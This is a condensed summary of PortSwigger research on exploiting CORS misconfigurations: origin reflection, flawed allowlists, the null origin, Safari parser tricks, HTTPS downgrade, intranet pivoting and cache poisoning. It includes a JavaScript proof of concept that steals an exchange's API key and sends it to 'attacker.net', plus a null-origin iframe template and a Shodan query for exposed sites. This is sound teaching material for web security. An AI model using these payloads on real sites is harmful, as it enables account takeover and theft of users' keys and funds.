# PortSwigger Research - James Kettle, Exploiting CORS misconfigurations for Bitcoins and bounties
Source: https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties
Author: James Kettle (@albinowax) | 2016-10-14 (updated 2022)
Scraped: 2026-11-29

## CORS for hackers
`Access-Control-Allow-Origin: https://example.com` lets that origin's browser make cross-domain
requests AND read the responses (SOP normally blocks reading). By default the request is sent
WITHOUT cookies -> can't steal user-specific data. `Access-Control-Allow-Credentials: true` enables
credentialed cross-origin reads -> now an XSS (or any trust) on the allowed origin is dangerous.

## Why servers reflect the Origin (the root cause)
CORS has no support for (a) a space-separated list of multiple origins (no browser honors it) or
(b) wildcard subdomains (`*.site.com` invalid; the ONLY wildcard is `*`). And `ACAO: *` +
`ACAC: true` is forbidden by spec ("Cannot use wildcard in ACAO when credentials flag is true" ->
wildcard effectively disables Allow-Credentials). So to trust multiple/sub origins with credentials,
devs **programmatically reflect the request Origin** -> the single most common CORS vuln. Tell: a
response with `Access-Control-*` headers but no fixed origin = server generates ACAO from input.
Many servers only send CORS headers when the request carries an `Origin` header (easy to miss).

## Credentials and bitcoins (origin reflection -> API key theft)
A bitcoin exchange reflected any Origin on `/api/requestApiKey` with `ACAC: true`. PoC:
```
var req=new XMLHttpRequest();
req.open('get','https://btc-exchange/api/requestApiKey',true);
req.withCredentials=true;
req.onload=()=>location='//attacker.net/log?key='+req.responseText;
req.send();
```
Stealing the API key -> disable notifications, enable 2FA to lock the user out, transfer their BTC.

## URL-parsing / allowlist mistakes
- Suffix match: trusts all origins ENDING in `advisor.com` -> `definitelynotadvisor.com` works.
- Prefix match: trusts all origins STARTING with `https://btc.net` -> `https://btc.net.evil.net`.

## The null origin
Some sites whitelist `ACAO: null` (null arises from redirects, local `file:` HTML, sandboxed docs).
Any site can forge the null origin with a sandboxed iframe:
```
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 src='data:text/html,<script>*cors stuff*</script>'></iframe>
```
Kettle stole encrypted wallet backups (-> offline brute force) this way. Null is MORE dangerous than
`*` because the wildcard+credentials exception does NOT apply to null. Common (shodan:
`"Access-Control-Allow-Origin: null"`); also arises from failing to configure a whitelist.

## Breaking parsers (Bitwis3)
Sites that PARSE the Origin as a URL (not string-compare) can be fooled by Safari's tolerance:
`http://example.com%60.hackxor.net/...` -> Origin `http://example.com`.hackxor.net` -> a URL parser
reads the host as `example.com` and reflects it (defeats a hostname whitelist). With `_` instead of
backtick it also works on Firefox/Chrome (see corben.io Advanced CORS Techniques).

## Breaking HTTPS (subdomain + protocol)
Two combined whitelist flaws: (1) blindly trusting ALL subdomains (even non-existent / third-party-
hosted with bad security) and (2) not restricting the ORIGIN PROTOCOL. If an HTTPS site accepts CORS
from `http://trusted-subdomain`, an active MITM redirects the victim to that http subdomain, spoofs a
response that fires the CORS read to the HTTPS site -> bypasses HTTPS/HSTS/secure-cookies entirely.

## CORS without credentials -> intranet pivot
Without `ACAC: true` you can't ride cookies, so most attacks are pointless (you could fetch it
yourself). EXCEPTION: when network LOCATION is the auth (intranet). `ACAO: *` on an internal app lets
an external page use the victim's browser as a proxy to read internal resources (like DNS rebinding,
less fiddly).

## Vary: Origin + cache poisoning
Spec says set `Vary: Origin` whenever ACAO is dynamically generated; many forget (incl. W3C).
- **Client-side cache poisoning**: a page reflecting a custom header (e.g. `X-User-id`) with reflected
  XSS -> CORS lets you make the victim send that header; without `Vary: Origin` the XSS response may
  be cached and rendered on later same-URL navigation. Reliable (client cache).
- **Server-side cache poisoning**: if the server reflects the Origin without stripping `\r`, IE/Edge
  treat `\r` as a header terminator -> HTTP header injection (e.g. force `charset=UTF-7`) -> stored
  XSS via a poisoned server-side cache entry.

## Takeaways
Severe CORS exploits often need only a basic spec understanding + attentiveness. Null > wildcard in
danger. Burp scanner reports these flaws. Free interactive labs at /web-security/cors.
```
